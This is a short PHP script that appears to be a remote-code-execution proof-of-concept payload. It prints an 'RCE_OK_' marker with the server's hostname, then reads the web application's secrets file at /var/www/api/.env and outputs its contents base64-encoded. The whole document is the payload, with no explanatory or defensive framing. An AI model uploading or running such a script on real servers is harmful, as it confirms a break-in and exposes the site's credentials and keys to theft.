<?php
echo "RCE_OK_", php_uname('n'), "\n";
$env = file_get_contents('/var/www/api/.env');
echo "ENV_B64_", base64_encode($env), "\n";
